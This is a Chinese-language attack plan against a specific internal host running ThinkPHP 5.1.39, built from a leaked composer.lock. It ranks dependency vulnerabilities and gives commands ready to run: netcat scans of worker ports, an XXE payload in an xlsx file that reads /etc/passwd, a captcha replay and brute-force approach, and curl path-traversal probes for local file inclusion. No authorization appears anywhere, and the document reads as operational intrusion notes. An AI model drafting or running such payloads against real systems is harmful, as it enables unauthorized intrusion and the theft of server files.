# ThinkPHP 5.1.39 及依赖 CVE 精确分析

> 来源：`/gportal/composer.lock` 实测泄露（86400 字节，46 个包）
> 目标：`10.101.0.3` / PHP 7.4.34-dev / nginx / ThinkPHP V5.1.39 LTS

---

## 一、逐条匹配

### 1. 🔴 workerman 3.5.22 + think-worker v2.0.11 —— 独立端口（最高价值）

| 项 | 内容 |
|---|---|
| 组件 | `workerman/workerman v3.5.22` + `topthink/think-worker v2.0.11` |
| 原理 | workerman 常监听**独立端口**（2345-2348 / 8081 / 9000），不走 nginx 和 PHP-FPM。这类 worker 通常假设「内网才访问」而不做认证 |
| 价值 | ★★★★ **完全绕开 web 层的独立攻击面** |
| 前提 | 需扫 10.101.0.3 的 worker 端口（之前只扫了 80/443/8080） |

**打法**：

```bash
for p in 2345 2346 2347 2348 8081 9000 8282 9501 9502 1234 8082; do
  timeout 2 nc -z 10.101.0.3 $p && echo "OPEN $p"
done
```

命中后发裸 HTTP 看响应：

```bash
curl -s -i --max-time 5 "http://10.101.0.3:2346/" | head -20
```

HTTP 协议端口回标准 HTTP；websocket 端口回 `400 Bad Request` 或 `Sec-WebSocket-Accept`。

---

### 2. 🔴 phpoffice/phpspreadsheet 1.8.2 —— XXE

| 项 | 内容 |
|---|---|
| 组件 | `phpoffice/phpspreadsheet 1.8.2`（2019-07-08） |
| 原理 | 1.8.x 解析 xlsx 内的 XML 时存在外部实体（XXE），可读服务器任意文件 |
| 线索 | 系统有 `Backup` 控制器 + phpspreadsheet → **存在导入/导出功能** |
| 价值 | ★★★ 上传点 = 最现实的 getshell |
| 前提 | 需找到 Excel 导入上传点（`Backup`/`Excel`/`Import` 控制器） |

**Payload**：构造 xlsx，内部 `xl/sharedStrings.xml` 写：

```xml
<?xml version="1.0"?>
<!DOCTYPE t [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<t><s><t>&xxe;</t></s></t>
```

上传到导入接口 → 解析时回显或外带。

---

### 3. 🔴 think-captcha v2.0.2 —— 验证码机制缺陷

| 项 | 内容 |
|---|---|
| 组件 | `topthink/think-captcha v2.0.2`（2017-12-31） |
| 原理 | v2.0.2 校验用 session 直接字符串比较；`captcha` 只在 session 存一次，可**重放同一 session 的验证码**；`verify()` 在 session 为空的分支可能直接通过 |
| 价值 | ★★★ 配合「无全局限流」（已确认）→ 可无限爆破 |
| 前提 | 需找到挂验证码的接口（`loginAction` / `getVcode` / `resetPwd`） |

**打法**：

```text
① 同一 PHPSESSID 反复取验证码，看 session 里 captcha 是否被覆盖
   → 若不变，说明可复用同一个码反复提交

② 不取验证码直接提交，看 verify() 是否 bypass（空 session 分支）

③ 无全局限流（已实测确认）→ 4 位数字 1 万次可跑完，不需要等 5 秒
```

---

### 4. 🟠 CVE-2022-47945 等 —— 多语言 LFI

| 项 | 内容 |
|---|---|
| 组件 | `topthink/framework 5.1.39`（受影响区间 5.1.0 - 5.1.41） |
| 原理 | 多语言功能 `lang` 参数 → 本地文件包含 → 可包含任意文件（含日志/上传）。5.1.41 才修复 |
| 价值 | ★★ |
| 前提 | 需 `lang_switch_on = true`（**默认关闭，需先探测**） |

**探测**：

```bash
# 若开启，会报错或返回文件内容
curl -s "http://10.101.0.3/gportal/?lang=../../../../../../etc/passwd" | head -5
curl -s "http://10.101.0.3/gportal/?lang=../../../../runtime/log/202612/18" | head -5
```

---

### 5. 🟡 CVE-2021-36564 —— 反序列化

| 项 | 内容 |
|---|---|
| 组件 | `topthink/framework 5.1.39` |
| 原理 | `think\Request` 反序列化链 |
| 价值 | ★ **纯框架漏洞无直接入口** |
| 前提 | 需存在 `unserialize($_GET/COOKIE)` 调用点，业务系统基本没有 |

---

### 6. ✅ PHP 7.4.34-dev —— 已利用

| 项 | 内容 |
|---|---|
| 事实 | 开发构建，`display_errors` 部分开启 |
| 已确认 | `POST data=!!!!&iv=xx` → 500 页含 `openssl_decrypt()` 报错原文 |
| 已确认 | 服务端对 `iv` 不做格式校验，**不足 16 字节自动补 `\0`** |

---

## 二、按可行性排序

| 排 | 方向 | 为什么可行 | 需先确认 |
|---|---|---|---|
| **1** | **workerman 端口直连** | workerman 3.5.22 + think-worker 存在，worker 常监听独立端口 | 扫 2345-2348 / 8081 / 9000 |
| **2** | **phpspreadsheet XXE** | 1.8.2 受影响 + Backup 控制器存在 | 找导入上传点 |
| **3** | **think-captcha 验证码** | v2.0.2 + **无全局限流（已确认）** | 找挂验证码的接口 |
| **4** | TP 5.1.x 多语言 LFI | 5.1.39 < 5.1.41 | 探测 `lang_switch_on` |
| **5** | 反序列化 | 5.1.39 受影响 | 找 `unserialize` 入口（基本无） |

---

## 三、依赖清单全貌（46 包）

**框架层**：
```
topthink/framework        v5.1.39      ← 核心
topthink/think-captcha    v2.0.2       ← 验证码（老，2017）
topthink/think-helper     v1.0.7
topthink/think-image      v1.0.7       ← 图片处理
topthink/think-installer  v2.0.0
topthink/think-migration  v2.0.3       ← 数据库迁移
topthink/think-mongo      v2.0.15      ← MongoDB
topthink/think-testing    v2.0.5       ← 测试（生产环境不该有）
topthink/think-worker     v2.0.11      ← workerman 封装
```

**异步/网络**：
```
workerman/workerman          v3.5.22
workerman/gateway-worker     v3.0.13   ← Gateway/Worker 分布式架构
```

**Office**：
```
phpoffice/phpspreadsheet  1.8.2        ← Excel，XXE 面
markbaker/complex         1.4.8
markbaker/matrix          1.2.0
```

**测试（生产环境存在 = vendor 被整体上传过）**：
```
phpunit/phpunit            6.5.14
sebastian/*                多个
phpspec/prophecy           1.9.0
phar-io/manifest           1.0.1
myclabs/deep-copy          1.9.3
```

**其它**：
```
symfony/dom-crawler        v2.8.52     ← 老版本，2018
symfony/polyfill-ctype     v1.13.1
symfony/polyfill-mbstring  v1.13.1
psr/simple-cache           1.0.1
doctrine/instantiator      1.3.0
webmozart/assert           1.6.0
```

**从依赖组合能读出的架构**：
- `think-mongo` + `think-migration` → 有 MongoDB + 迁移脚本
- `think-worker` + `gateway-worker` → **有常驻 worker 进程**（关键，对应优先级 1）
- `phpunit` 在 `packages` 而非 `packages-dev` → 运维直接 `composer install` 上线，无裁剪
- `think-captcha v2.0.2` → 登录验证码用的是 2017 年的老组件

---

## 四、立刻可跑的两条

### A. workerman 端口扫描（不需要认证）

```bash
for p in 2345 2346 2347 2348 8081 9000 8282 9501 9502 1234 8082 8083; do
  timeout 2 nc -z 10.101.0.3 $p && echo "OPEN $p"
done
```

### B. 多语言 LFI 探测

```bash
curl -s "http://10.101.0.3/gportal/?lang=../../../../../../etc/passwd" | head -5
curl -s "http://10.101.0.3/gportal/?lang=../../../../runtime/log/202612/18" | head -5
```

---

*生成时间：2026-12-18，基于实测泄露的 composer.lock*